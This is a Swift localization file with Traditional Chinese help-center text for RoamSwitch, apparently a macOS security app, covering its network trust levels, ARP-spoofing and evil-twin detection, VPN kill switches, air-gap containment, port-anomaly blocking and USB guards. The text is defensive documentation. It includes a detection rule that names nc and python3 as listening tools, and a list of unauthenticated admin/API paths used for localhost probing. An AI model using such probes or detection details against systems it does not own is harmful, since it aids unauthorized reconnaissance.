// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.24 (build 264).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// Traditional Chinese (zh-Hant, Taiwan usage) content for `RoamSwitchKnowledgeBase`.
// Translated from the English source (`RoamSwitchKnowledgeBaseContent_en.swift`).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsZhHant() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "RoamSwitch 功能規格與內部架構指南",
            featuresIntro: "完整說明 RoamSwitch 每一項安全功能的運作方式、預設值與限制。",
            alertsTitle: "RoamSwitch 通知與警告訊息處理指南",
            alertsIntro: "RoamSwitch 顯示的每一種通知橫幅、警告與緊急視窗，包含發生原因、自動採取的防禦措施，以及建議的逐步處理方式。",
            settingsTitle: "RoamSwitch 設定與操作指南",
            settingsIntro: "RoamSwitch 每一項設定、開關、允許清單與政策的逐步設定說明。",
            troubleshootingTitle: "RoamSwitch 疑難排解與常見問題",
            troubleshootingIntro: "關於常見問題、權限與批准、Homebrew / ClamAV / blueutil 安裝、誤判處理，以及隱私設計的權威解答。",
            summary: "概要",
            overview: "概覽",
            detailsHeading: "詳細資訊與原因",
            adviceHeading: "處理方式",
            recommendation: "建議",
            bestPractice: "最佳做法",
            advice: "建議"
        )
    }

    static func contentZhHant() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresZhHantNetwork())
        list.append(contentsOf: featuresZhHantMalware())
        list.append(contentsOf: featuresZhHantAudit())
        list.append(contentsOf: alertsZhHantNetwork())
        list.append(contentsOf: alertsZhHantMalware())
        list.append(contentsOf: settingsZhHant())
        list.append(contentsOf: troubleshootingZhHantSetup())
        list.append(contentsOf: troubleshootingZhHantOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresZhHantNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "自動網路安全切換 & PF 封包過濾器（3 個等級）",
                summary: "將目前網路的閘道 MAC 位址與您已註冊的網路比對，並自動套用該網路的保護等級。未註冊的網路則套用「外出預設保護」等級（初始值為最大鎖定）。免費版即可使用。",
                details: """
                • 🟢 信任（開放－解除保護）：例如住家。防火牆關閉；允許共享服務（SSH / SMB / 螢幕共享）與 AirDrop。
                • 🟡 平衡（防火牆與隱形模式）：例如公司或行動熱點分享。macOS 防火牆封鎖所有傳入連線，並開啟隱形模式。不會回應來自外部的 ping（ICMP 回應要求），經由 Tailscale 通道的除外。與最大鎖定不同，檔案共享、螢幕共享與遠端登入（SSH）不會停止，但其他裝置無法使用。需要接受外部連線或回應 ping 的網路，請設為 🟢 信任。
                • 🔴 最大鎖定（阻斷共享並停用 AirDrop）：咖啡廳、公共 Wi-Fi、未註冊的網路。封鎖所有連入連線、拒絕來自外部的檔案共享與螢幕共享連線（服務繼續執行）、停用 AirDrop。不會回應來自外部的 ping（ICMP 回應要求），經由 Tailscale 通道的除外。遠端登入（SSH）不會停止，由防火牆拒絕來自其他裝置的連線。
                • 判斷方式：網路變更時會讀取閘道的 MAC 位址並與已註冊網路比對。不會改變閘道的路徑事件（DHCP 更新、Wi-Fi 漫遊）不會觸發完整重新判斷。
                • 內部運作：特權輔助工具 `RoamSwitchHelper`（透過 XPC）管理專用的 `pfctl` 錨點，封包會在核心層級被丟棄。
                • 手動覆蓋：可在「手動覆蓋」中為每個等級選擇「直到網路中斷 (推薦)」「僅1小時」「僅4小時」或「直到手動解除」（參見 set_manual_override）。
                • 依本機狀態降級（Pro，預設開啟）：即使處於登錄為「信任（開放）」的網路，只要本機記錄有入侵跡象，就維持在標準保護。跡象是指勒索軟體（誘餌檔案、熵）、與 XProtect 連動的執行階段威脅、憑證蜜罐權杖、瀏覽器憑證、反向 Shell、處理程序執行記錄器或自動啟動項目（LaunchAgent/Daemon、Shell 啟動檔案等）中重要度為 high 以上、且發生在最近 6 小時內的記錄（時間窗可用 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N` 設為 1～72 小時）。由人以「解除」或「允許」關閉的記錄不計入。ARP、網路設定、SSH 暴力破解、連接埠異常與 ClickFix 並非本機遭入侵，因此不計入。只降到標準保護，不會降到最大鎖定；手動覆蓋期間與 Air-Gap 期間不會變更。每分鐘以及記錄增加時重新檢查，降級與恢復時各通知一次。按選單中的「已確認（恢復信任）」後，此前的跡象不再計入，並立即恢復。可透過選單中的「存在入侵跡象時，將信任網路維持在標準保護 (Pro)」關閉。
                • 切換通知：防護級別改變時（包括手動固定和最大鎖定），會通知原級別、新級別和原因（手動、已登記網路、未登記網路、未連線），並保留在通知歷史中。重複套用同一級別以及啟動後的首次套用不會通知。依本機狀態的降級與恢復使用上面的專用通知。
                """,
                recommendation: "透過「註冊目前網路」把住家與其他安全的辦公室註冊起來，其餘場所讓最大鎖定自動套用即可。"
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "網路歷史學習 & 邪惡雙胞胎（仿冒 Wi-Fi）偵測 (Pro)",
                summary: "僅在這台 Mac 上學習每個 Wi-Fi SSID 曾使用過哪些閘道 MAC 位址，當您加入一個名稱與過去使用過的網路極為相似的未知 SSID 時，會警告可能是邪惡雙胞胎（假冒基地台）。",
                details: """
                • 學習內容：針對每個 SSID 記錄觀察到的閘道 MAC 位址（每個 SSID 最多 8 組，可支援 Mesh Wi-Fi），儲存於 `~/Library/Application Support/RoamSwitch/network_history.json`。最多保留 200 個 SSID，最舊的優先淘汰。所有資料都不會傳出裝置。
                • 相似度判斷：使用不分大小寫的編輯距離（Levenshtein distance）。少於 6 個字元的名稱不列入判斷，且允許的距離會隨長度緩慢增加（1 到 2 個字元），因此像「ASUS」或「TP-Link_5G」這類常見預設 SSID 的偶然重複永遠不會觸發警告。
                • 誤判控制：同一個閘道硬體廣播的第二個 SSID（訪客網路、改名的路由器）不會被標記。已知 SSID 搭配新的閘道 MAC（路由器更換）只會被記錄，不會單獨發出警告。
                • 偵測到 ARP 詐騙期間會跳過觀察，避免將攻擊者的 MAC 學習為合法紀錄。
                • 此警告為即時通知，於 Pro 版發送。已學習的歷史記錄可透過 MCP 工具 `get_network_history` 取得。
                • macOS 不會把 Wi-Fi 名稱(SSID)提供給沒有定位服務權限的 App。沒有名稱時,無法偵測名稱相似的偽造存取點。選單會顯示「已連線(無法取得名稱)」,加密類型仍可在沒有名稱的情況下檢查。選擇該選單項目可查看原因,並可視需要要求定位服務權限(RoamSwitch 不會讀取 Mac 的位置)。
                """,
                recommendation: "若收到此警告，請不要在該 Wi-Fi 上輸入帳密，並確認真正的網路名稱與所在位置。VPN 隧道（feat_vpn_tunnel）是最可靠的因應方式。"
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "ARP 詐騙（網路冒充）偵測 & 自動封鎖 (Pro)",
                summary: "偵測同一網路內攻擊者冒充路由器以竊聽或竄改流量的 ARP 詐騙（中間人攻擊）。在最大鎖定的網路上會立即斷網，其他等級則僅發出通知，交由您決定。",
                details: """
                • 偵測方式：預設閘道的 IP 位址不變，但其 MAC 位址突然改變。除了網路變更事件外，也有專門的 15 秒輪詢，可捕捉在連線期間才開始的攻擊。
                • 回應方式：在最大鎖定的網路上，會立即進行氣隙圍堵（feat_airgap_containment）。在信任或平衡等級的網路上僅發出通知，您也可以從「連接埠與裝置監控」選擇「偵測到 ARP 詐騙 — 立即全部斷網」來手動觸發圍堵。這樣可避免路由器重開機或 Mesh 漫遊造成誤觸發，也能防止單一偽造 ARP 封包被利用成自我斷網的攻擊手段。
                • 預設值：首次啟用 Pro 授權時，選單項目「偵測到 ARP 欺騙（網路冒充）時自動封鎖 (Pro)」會自動開啟（set_pro_default_guards）。
                • 定位：這是事後的因應措施。事先預防則由閘道 ARP/NDP 固定（feat_gateway_arp_lock）與 VPN 隧道（feat_vpn_tunnel）負責。
                • 事件會以 MITRE ATT&CK T1557 記錄在事件時間軸（feat_containment_incident_timeline）中。
                """,
                recommendation: "請保持開啟。若需要更強的中間人攻擊防護，可加開 VPN 隧道；若想在不增加基礎設施的情況下事先預防，可加開閘道 ARP/NDP 固定。"
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "閘道 ARP/NDP 固定（預防性）(Pro)",
                summary: "加入不受信任的網路時，將閘道、IPv6 路由器與同一連結上任何 DNS 伺服器的 MAC 位址固定為靜態鄰居快取項目，在 ARP/NDP 詐騙的中間人攻擊發生前就先行防範。預設為關閉。",
                details: """
                • 啟用方式：「連接埠與裝置監控」→「在不受信任的網路上固定閘道 ARP/NDP（預防）(Pro)」。
                • 運作方式：連線時讀取目前的 MAC 位址，並由輔助工具透過 `arp -s` / `ndp -s` 將其固定為永久項目。之後核心會忽略針對這些 IP 的偽造 ARP 回覆與鄰居通告。
                • 範圍：僅限上述三種項目。不會在信任（開放）網路上固定，因此住家路由器重開機不會中斷連線。每次網路變更時都會清除並重新固定。
                • 限制（首次使用即信任）：信任第一次觀察到的 MAC，因此若攻擊者在您連線前就已存在，其 MAC 也可能被固定下來。若無法接受此前提，請改用 VPN 隧道。
                • 會反映在「Mac 安全稽核」的「閘道 ARP 固定（預防性中間人攻擊防護）」項目中。
                """,
                recommendation: "在難以使用 VPN 時，這是一項輕量的中間人攻擊防護。也可以與 VPN 隧道併用（VPN 是主要防線，這是輔助措施）。"
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "VPN 隧道（WireGuard / Tailscale，含終止開關）(Pro)",
                summary: "在不受信任的網路上自動建立加密隧道，讓中間人攻擊只能看到密文。可選擇 WireGuard（設定檔）或 Tailscale（出口節點）作為後端。不依賴 L2（ARP/NDP）的完整性，是主要的反中間人攻擊防線。不需要 Network Extension 授權。",
                details: """
                • 後端選擇：「連接埠與裝置監控」→「VPN 隧道 (不受信任網路的中間人攻擊防護) (Pro)」→「後端」，選擇 WireGuard 或 Tailscale。只有選定的後端會運作。
                • WireGuard：需要 Homebrew 的 `wireguard-tools`（`brew install wireguard-tools`）。以「匯入 WireGuard 設定 (.conf)…」載入設定檔。設定檔須由您自行準備（Mullvad、IVPN、Proton VPN、自架伺服器、公司提供等）；RoamSwitch 不提供 VPN 伺服器。
                • WireGuard 終止開關：pf 執行「block drop all」，僅放行 lo、隧道介面、與端點的 UDP 交握、DHCP 與 ICMP。隧道中斷時完全不會外洩明文。
                • 設定檔中的 `DNS`:如果已填寫,連線期間使用該 DNS,不使用 DNS 威脅防護的安全 DNS。中斷連線後會依照 DNS 威脅防護的設定自動恢復。設定中沒有 `DNS` 時,會繼續使用安全 DNS。
                • Tailscale：適合已在使用 Tailscale 的使用者。RoamSwitch 不會安裝或登入，只會讀取 `tailscale status` 並執行 `tailscale set --exit-node=<節點>`。必須選擇出口節點（所有流量都會經過該節點）。若所選出口節點離線，會顯示在狀態列中。使用中停止時會通知一次，並且不會中斷 VPN。因離線而停用的節點恢復連線後，會自動重新連線。
                • Tailscale 只能使用 Homebrew 版的 CLI：`brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`。App 版（App Store 版和官網下載的 App 版）無法從應用程式外部以 `tailscale set` 控制，因此請在 Tailscale App 內選擇出口節點，RoamSwitch 僅負責顯示狀態與終止開關。
                • Tailscale 終止開關（預設關閉，須自行開啟）：pf 僅放行 lo、Tailscale 的 utun、CGNAT 100.64.0.0/10、DNS、STUN 3478、41641、TCP 443（不限目的地，DERP 也使用）、DHCP 與 ICMP。比 WireGuard 寬鬆（屬於「不易外洩」而非完全防洩），且在某些環境下可能干擾 Tailscale 自身的連線，因此設為選用。HTTPS 和 DNS 通訊不會被阻擋，可能會在 VPN 之外傳輸。使用自行架設的 Headscale 時，請讓它在 443 連接埠監聽。若使用其他連接埠，在終止開關啟用期間重新啟動 Tailscale 後將無法連線。此時請先選擇「斷線」，再重新連線。
                • 自動化：在不受信任的網路上建立隧道／出口節點，在受信任的網路上中斷。在 WireGuard 中選擇「斷線」後，在切換到其他網路或選擇「立即連線」之前不會連線。授權不再有效時，切換到其他網路或選擇「斷線」後，會關閉隧道與終止開關並通知一次。解除授權啟用後，RoamSwitch 連線的 VPN 與終止開關會立即關閉。
                """,
                recommendation: "若經常使用公共 Wi-Fi，這是最有效的防護。已使用 Tailscale 的使用者：安裝 CLI 並選擇 Tailscale 後端加上出口節點。否則以 `brew install wireguard-tools` 搭配 VPN 供應商的 `.conf` 檔是最簡便的方式。"
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "緊急氣隙圍堵（全面斷網、關閉 Wi-Fi 無線電、自動復原保護機制）",
                summary: "偵測到重大威脅（勒索軟體、XProtect 惡意軟體判定、ARP 詐騙、ClickFix）時使用的共用緊急圍堵機制，會封鎖所有連入與連出流量。同時會切斷已經建立的連線。低可信度的觸發（如 ClickFix）即使發生當機或重新開機，網路最多也會在 10 分鐘內自動恢復；高可信度的觸發（勒索軟體誘餌檔案、XProtect 判定、最大防護網路中的 ARP 詐騙、從 ARP 詐騙警告中按下「立即全部斷網」手動啟動的 ARP 圍堵）不會自動放行：完全切斷最長 1 小時後，轉入繼續阻擋新的對外連線的降級模式。",
                details: """
                • 運作方式：特權輔助工具載入 pf 的「block drop all」（迴路介面除外）並讀回確認。連出流量也會被切斷，可阻止金鑰或資料外洩至 C2 伺服器。若套用失敗，最多重試 3 次（每次逾時 8 秒）；若仍失敗，會顯示「自動斷網失敗」並要求您手動中斷連線。系統絕不會宣稱已隔離但實際上沒有生效。
                • 關閉 Wi-Fi 無線電：pf 只能丟棄封包，介面卡本身仍會保持關聯，因此 ARP 詐騙、勒索軟體與 XProtect 圍堵也會透過 `networksetup` 關閉 Wi-Fi 無線電本身（預設開啟；內部設定 `RoamSwitch.AirGapAutoWiFiKillEnabled`）。ClickFix 圍堵則不會關閉無線電。
                • 解除：從緊急視窗或通知解除後，會移除 pf 封鎖並重新開啟 Wi-Fi。選單列中的「解除 Air-Gap 隔離」永遠可用，免費版也可以，即使 Pro 授權在事件進行中到期也一樣。隔離狀態通知（已啟動、降級、已解除、失敗）同樣會送達免費使用者；偵測警示本身仍屬於 Pro。
                • 保護機制：若一直沒有人解除（包括應用程式當機或 Mac 重新開機之後），輔助工具端的計時器會依觸發的可信度處理。低可信度（ClickFix、一般啟發式偵測、沒有警告的一般手動氣隙）：10 分鐘後強制解除氣隙並恢復 Wi-Fi 無線電。高可信度（勒索軟體誘餌檔案、XProtect 判定、最大防護網路中的 ARP 詐騙、從 ARP 詐騙警告中按下「立即全部斷網」手動啟動的 ARP 圍堵）：完全氣隙最長 1 小時，之後轉入降級模式。降級模式下新的對外連線（DHCP 除外）仍被阻擋，但會重新開啟 Wi-Fi 無線電，方便您查看所連的網路；它不會因時間到了而自動放行。由勒索軟體誘餌檔案或 XProtect 判定引起的隔離，會一直持續到您手動解除。由 ARP 詐騙引起的隔離，在您手動解除或再次檢查確認原因已消除時解除。再次檢查大約從完全阻斷 10 分鐘後開始，確認原因已消除時，無需等待 1 小時上限即可解除（與 Linux 版相同）；Wi-Fi 無線關閉期間無法讀取 ARP 快取，因此要等降級模式恢復無線後才會檢查。對於 ARP 圍堵，再次檢查會讀取 ARP 快取（僅在閘道項目遺失時，先在鏈路上傳送 1 次 ARP 請求；它不是 IP 流量，不會被隔離攔截），只有在至少 60 秒內連續 3 次都看到閘道的可信 MAC 時，才認定原因已消除（MAC 不符、項目遺失或未完成、MAC 重複、無法讀取都會重新計數）。氣隙啟動時以及轉入降級模式時，已建立的連線都會被切斷。
                • 開機閘：開機後、應用程式尚未套用政策之前，會生效一道預設拒絕的 pf 開機閘，最多 90 秒後自動解除。
                """,
                recommendation: "圍堵啟動時，請先閱讀通知內容，結束可疑的應用程式並執行掃描，再進行解除。若確定是誤判，可立即解除。"
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "自動封鎖未知監聽連接埠 & 開發伺服器隔離 (Pro)",
                summary: "監控所有正在監聽的 TCP 連接埠，當一個先前未曾對外開放的執行檔突然開始在 0.0.0.0 上監聽時，會封鎖該連接埠來自區域網路的存取。開發伺服器與本機 AI 伺服器也能一鍵隔離至僅限 127.0.0.1。",
                details: """
                • 監控方式：每 2 秒掃描一次監聽中的連接埠（libproc 讀不到結果而改用 lsof 時，每 5 秒一次）。判斷依據為執行檔路徑，因此已知的應用程式只是換了連接埠並不會觸發。啟用後的當下狀態會被記錄為基準線。
                • 自動封鎖：當未知的執行檔開始對外開放連接埠時，pf 只會封鎖外部存取（Mac 本機與 localhost 仍可使用）。此機制可在不知道惡意軟體家族的情況下，捕捉零時差漏洞植入的後門。
                • 排除項目：位於 `/System/Library` 或 `/usr/libexec` 下、由 Apple 簽署的系統常駐程式（例如 rapportd，為 Handoff、AirPlay、AirDrop 所需）。位於 `/usr/bin` 下的通用工具，例如 `/usr/bin/python3` 或 `/usr/bin/nc`，仍會被標記。
                • 高風險服務：辨識常見的預設無驗證服務，例如 Redis（6379）、MongoDB（27017）、Memcached（11211）、Elasticsearch（9200）、VNC（5900），以及本機 AI 伺服器如 Ollama（11434）、LM Studio（1234）、Gradio（7860）、vLLM（8000）。
                • 開發伺服器隔離：從「外部公開連接埠」開啟該連接埠並選擇「🛡️ 連接埠安全漏洞診斷…」→「執行外部隔離」，將其限制為僅限 127.0.0.1（Pro）。
                • 誤判處理：可用通知中的「允許」按鈕，或從連接埠稽核畫面永久允許。關閉此防護（或授權過期）會釋放所有由其建立的封鎖。
                • 自動解除：連續兩次確認自動阻斷的連接埠已恢復為僅在 127.0.0.1(本機內)監聽後，會自動解除該阻斷並記入通知歷史。若再次對網路開放，會再次阻斷。手動阻斷的連接埠不會被解除。
                • 預設值：首次啟用 Pro 時自動開啟。事件記錄可透過 MCP 工具 `get_port_anomaly_incidents` 取得。
                """,
                recommendation: "請將開發伺服器與本機 LLM 綁定至 `127.0.0.1`（例如 `OLLAMA_HOST=127.0.0.1 ollama serve`、`npm run dev -- -H 127.0.0.1`）。"
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "實證型漏洞驗證 — 預設關閉",
                summary: "針對這台 Mac 自身（127.0.0.1）偵測到的服務，以最小限度的唯讀探測確認它們是否真的能在未驗證的情況下回應。預設關閉，需明確自行開啟並在每次執行時再次確認。",
                details: """
                • 啟用方式：「連接埠與裝置監控」→「實證型漏洞驗證（主動可達性確認）」。這只會解鎖連接埠稽核畫面中的「執行實證驗證」按鈕，本身不會傳送任何內容，每次執行前都會先詢問「是否傳送驗證請求？」。
                • 僅限 127.0.0.1：絕不會傳送至其他主機。
                • 無驗證存取：對 Redis（PING）、Memcached（stats）、MongoDB（listDatabases）進行單次、短逾時、非破壞性的探測。
                • 通用開發伺服器：檢查 CORS 設定錯誤（反射 Origin 並允許憑證）、路徑穿越、開放重新導向、反射型 XSS（以 GET 送出不含指令碼的無害標記，確認其是否未經跳脫就輸出至頁面）與 SSRF（會請求所收到 URL 的伺服器，即使該 URL 指向本機上自建的監聽連接埠）。
                • 已知 CVE 版本比對：對於無需驗證即可存取的 Redis / Memcached，會以非破壞性查詢讀取版本，並與已知 CVE 版本範圍比對。不會傳送任何攻擊酬載。
                • 對開發伺服器的連接埠（127.0.0.1），還會檢查不需登入就能回應的管理頁面或 API（探測 webvuln-unauth-admin）。不帶 Cookie 與任何憑證，對固定的 7 個路徑（/admin、/api/admin、/api/users、/api/v1/users、/api/v1/user、/actuator/env、/swagger-ui/index.html）各發送 1 次 GET，只有在回應為 200 且包含資料（非空的 JSON 陣列、不是錯誤訊息的 JSON 物件、帶使用者表格的 HTML、Swagger UI）時才回報。登入頁面、重新導向、SPA 外殼以及 {"error":"unauthorized"} 都不會回報。它不會嘗試登入，不會猜測，也不會模糊測試。宣告的副作用是目標日誌中的痕跡與較多的請求。它用於找出只在瀏覽器端隱藏選單、卻沒有在伺服器端檢查授權的應用程式。
                • 也可透過 MCP 工具 `run_active_vuln_scan` 使用（其探測僅傳送至本機）。
                • 在 MCP 工具的結果中，若同一項檢查上一次被判定為沒有問題，對應的發現會帶有 `previouslySafeAt`（當時的時間）。這並不證明修正被還原：同一連接埠換成另一個程式時也會顯示相同。
                """,
                recommendation: "只有在想確認自己 Mac 上執行的 Redis、Docker、本機 LLM 等是否真的能在未驗證下被存取時，才需要開啟此功能。"
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "nmap NSE 補充掃描（實證型漏洞驗證的附加層）",
                summary: "僅在「實證型漏洞驗證」同時啟用時，使用系統已安裝的 nmap 對暴露連接埠額外執行「safe」類別的 NSE 指令碼，以補充本產品自身偵測所不具備的通訊協定涵蓋範圍（SSH 主機金鑰、SMTP 回應等）。結果是 nmap 自身的判定，本產品不做獨立驗證。",
                details: """
                • 自動執行：只要「實證型漏洞驗證（主動可達性確認）」已啟用即會自動執行，沒有獨立的開關設定。nmap 不會被自動安裝——僅當系統中已安裝（例如透過 Homebrew）時才會生效，否則不執行任何操作。
                • 指令碼選擇：`safe and not broadcast and not external`。僅靠「safe」類別本身並不足夠——`broadcast` 類指令碼會以多播/廣播方式查詢整個區域網路，而不僅是目標主機；`external` 類指令碼（如 `vulners.nse`）會將偵測到的服務/版本實際傳送給 vulners.com 等第三方。兩者都違背了本產品「僅存取 127.0.0.1、絕不接觸任何其他主機或外部伺服器」的設計原則，因此被排除。
                • 逾時：每個指令碼 15 秒（`--script-timeout 15s`）。部分「safe」指令碼針對非標準 HTTP API 可能無限期執行，若無此限制會導致其他連接埠的結果遺失。
                • 範圍：與「實證型漏洞驗證」自身相同的、已確認開放的連接埠。
                """,
                recommendation: "請將 nmap 的發現僅作為參考資訊，核實內容後如確實相關再採取行動。"
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "非法 USB / BadUSB 實體連接埠防護（鍵盤批准 & 按鍵節奏分析）(Pro)",
                summary: "當未知的 USB 鍵盤或改造過的傳輸線（Rubber Ducky、O.MG Cable、Flipper Zero 等）被接上時，會封鎖該裝置的按鍵輸入直到您核准為止，藉此防止自動化指令注入。同時也會分析按鍵間隔，若看起來像是腳本輸入就會發出警告。",
                details: """
                • 偵測方式：IOHIDManager 即時偵測新接上的鍵盤。內建鍵盤會自動被信任。
                • 封鎖方式：未核准的裝置會被獨佔佔用（IOHIDDevice seize），因此只有該裝置的按鍵輸入無法送達系統；其他鍵盤仍可正常使用。只有在無法佔用裝置時，才會退回使用需要輔助使用權限的 CGEventTap 封鎖。
                • 核准方式：最前端的視窗會提供「信任並允許」或「拒絕並保持攔截」。已允許的鍵盤會加入允許清單。
                • 按鍵節奏分析：封鎖期間仍會測量該裝置的按鍵間隔。累積至少 5 次間隔後，若平均值為 12 毫秒以下，或平均值為 45 毫秒以下且非常均勻（變異係數 0.35 以下），就會發出「呈現腳本輸入跡象」的警告。這捕捉的是人類無法做到的機械式速度與規律性，僅作為輔助證據，不會改變封鎖的判斷。
                • 預設關閉。可從「連接埠與裝置監控」→「非法 USB / BadUSB 實體連接埠防護 (Pro)」啟用；在「USB / BadUSB 防護設定…」中管理允許清單。啟用時，macOS 會要求「輸入監控」權限。未允許就無法偵測新連接的鍵盤。
                """,
                recommendation: "若使用外接鍵盤，請只以「信任並允許」核准您自己接上的裝置。任何觸發腳本輸入警告的裝置，都應一律拒絕並拔除。"
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "自動封鎖非法 USB 儲存裝置 & ClamAV 自動掃描 (Pro)",
                summary: "不在允許清單中的 USB 隨身碟或外接硬碟，會詢問您要允許還是退出，在您回答之前不會掛載（系統延伸功能未執行時，以唯讀方式掛載）。已允許的裝置連接後即可依設定的權限使用，ClamAV 掃描會在背景進行。",
                details: """
                • 監控方式：DiskArbitration 會立即捕捉外接／可移除磁碟區的掛載。
                • 未註冊的裝置：顯示對話框提供「允許讀寫」「以唯讀方式允許」或「退出」。在您回答之前不會掛載（系統延伸功能未執行時，重新以唯讀方式掛載）。選擇退出會立即卸載並退出。
                • 已允許的裝置：連接時立即套用允許清單中的權限（唯讀／讀寫），並在裝置可使用的狀態下於背景執行 ClamAV 掃描。只有硬體識別碼與允許時不同的裝置，才會在掃描結束前保持唯讀。
                • 感染：若發現惡意軟體，磁碟區會自動退出並發出緊急警示。
                • 重新格式化的磁碟機：若磁碟區 UUID 改變，但包含序號在內的硬體識別碼相符，則允許狀態會延續（僅供應商／產品編號一致並不算是相符）。
                • 涵蓋範圍：涵蓋透過儲存裝置進行的資料外洩與惡意酬載。偽裝成鍵盤的 HID 型 BadUSB 裝置則由 feat_usb_keyboard_guard 負責。
                """,
                recommendation: "只將工作用的 USB 隨身碟加入允許清單，處理敏感資料的 Mac 建議優先使用唯讀權限。"
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "在不受信任的網路自動關閉 Bluetooth (Pro)",
                summary: "當您加入套用最大鎖定的外出網路時，會自動關閉 Bluetooth，以降低遭受未經同意的配對與 BLE 攻擊的曝險，回到受信任的網路後會自動恢復。",
                details: """
                • 工具依賴：macOS 沒有讓應用程式切換 Bluetooth 電源的公開 API，因此 RoamSwitch 使用開源的 Homebrew 工具 `blueutil`（`brew install blueutil`）。若尚未安裝，選單會顯示安裝指引。
                • 恢復方式：只有在 RoamSwitch 關閉 Bluetooth 之前它原本是開啟的，才會在回到受信任網路時重新開啟；您在外出時自行做出的選擇不會被覆蓋。
                • 預設關閉：許多人在咖啡廳等場所會使用 AirPods 等裝置，若靜默切斷音訊將造成困擾，因此為自行開啟選項。
                • 如果之後找不到 blueutil,該防護什麼也不會做。選單會顯示「找不到 blueutil,已停止」,並發送一則通知。
                """,
                recommendation: "若外出時不使用 Bluetooth 配件，建議開啟此功能以避免電波掃描與未經同意的配對。"
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "週期性通訊偵測 (Pro,預設關閉)",
                summary: "當這部 Mac 上的某個程式以幾乎固定的間隔,反覆向同一個目標建立新連線時通知您。更新檢查和同步程式會這樣做,依固定週期聯絡自己伺服器的惡意軟體也會這樣做,所以通知只說明這些連線是週期性的,不會阻擋任何東西。僅限 Pro,預設關閉。",
                details: """
                • 開啟方式:選單項目「週期性通訊偵測 (Pro)」。即使有 Pro,預設也是關閉的。它執行在 RoamSwitch 的網路延伸功能(與連結保護相同的那個)之上,所以延伸功能未獲核准時什麼都不做(`get_guard_status` 中顯示為關閉,並帶有 `system_extension_not_approved` 或 `system_extension_not_active`)。
                • 什麼算週期性:一個程式向一個目標發起的新的對外 TCP 連線,間隔至少 12 次,平均間隔介於 20 秒到 15 分鐘之間,離散程度(變異係數)不超過 0.2。它只說明連線是週期性的,不判斷原因,因為更新檢查、同步程式和健康檢查也是週期性的。它不統計 UDP(QUIC);只保持一條連線不斷開的程式不會建立新連線,所以看不到;間隔不規則的也不在範圍內。
                • 通知內容:寫明程式和目標、平均間隔(秒)和連續連線的次數,並給出程式的路徑、簽章(團隊 ID 或未簽署)、離散程度、時間跨度(分鐘)以及啟動它的程式。同一個序列每天最多通知一次。一次發現很多個時,先逐條通知 5 個,其餘合併成一則通知。只通知,不阻擋任何東西。
                • 一開始就不通知的:帶有 30 家知名開發者(瀏覽器、同步、郵件與即時通訊、更新程式、開發工具,例如 Google、Microsoft、Mozilla、Dropbox、Slack、Zoom、Tailscale、Docker、GitHub、Anthropic)有效簽章的程式,系統資料夾中 macOS 自身的程式,以及 RoamSwitch 自己的程式。Apple 的 ssh、scp、sftp 依固定間隔連線私有位址 22 埠的情況,不通知,只記在通知歷史裡。連線到 RoamSwitch 事件轉送目標的通訊一律會通知,也無法停止,因為不起作用的目標必須被看到。
                • 停止通知:使用通知上的按鈕,或在選單項目「已停止的週期性通訊通知…」中輸入。可以停止的有三種:簽章的團隊 ID(該開發者的所有程式,簽章必須有效)、程式路徑(僅該路徑)、通訊目標(主機名稱或 IP 位址,連接埠可省略,必須完全一致)。通知上有停止這家公司通知的按鈕、停止這個程式通知的按鈕和「僅停止此通訊目標」。
                • 依通訊目標停止:「僅停止此通訊目標」停止的是通知中的程式與該通訊目標的組合,只針對這個程式連線該目標的情況。當一個程式連線很多目標時(例如執行虛擬機器的 App),不必再停止整個程式。對於通知無法用團隊 ID 或路徑指明的程式(shell、直譯器、python 或 curl 這類網路工具,或身分不明的程式),這個按鈕會針對所有程式停止該目標。
                • 已停止通知的清單把開發者名稱顯示為「開發者名稱(團隊 ID …)」,找不到名稱時顯示「開發者名稱不明(團隊 ID …)」。名稱是新增項目時從簽章讀取的,只用於顯示,從不用於比對。項目沒有期限,在您恢復之前一直保持停止。清單最多 64 筆,通知上的按鈕每天最多能停止 20 筆。視窗裡的「恢復所有已停止的通知」可以清空清單。已停止的通知不會送出,也不會記入通知歷史。
                • MCP:`get_guard_status` 的 `beaconPeriodicityWatch` 項目帶有 `userExclusionCount` 和 `userExclusions`(kind、value、配對的程式、developerName、addedAt、source),唯讀。無法透過 MCP 停止或恢復任何通知。`source` 表示該項目的新增方式(通知上的按鈕或手動輸入)。舊版本儲存的項目沒有此欄位。
                """,
                recommendation: "出現通知時,請確認程式的來源和通訊目標。認識的話,用通知上的按鈕停止它的通知。不認識的話,查看程式的路徑、簽章和啟動它的程式。"
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresZhHantMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "網頁與郵件保護（下載檔案自動掃描與隔離）(Pro)",
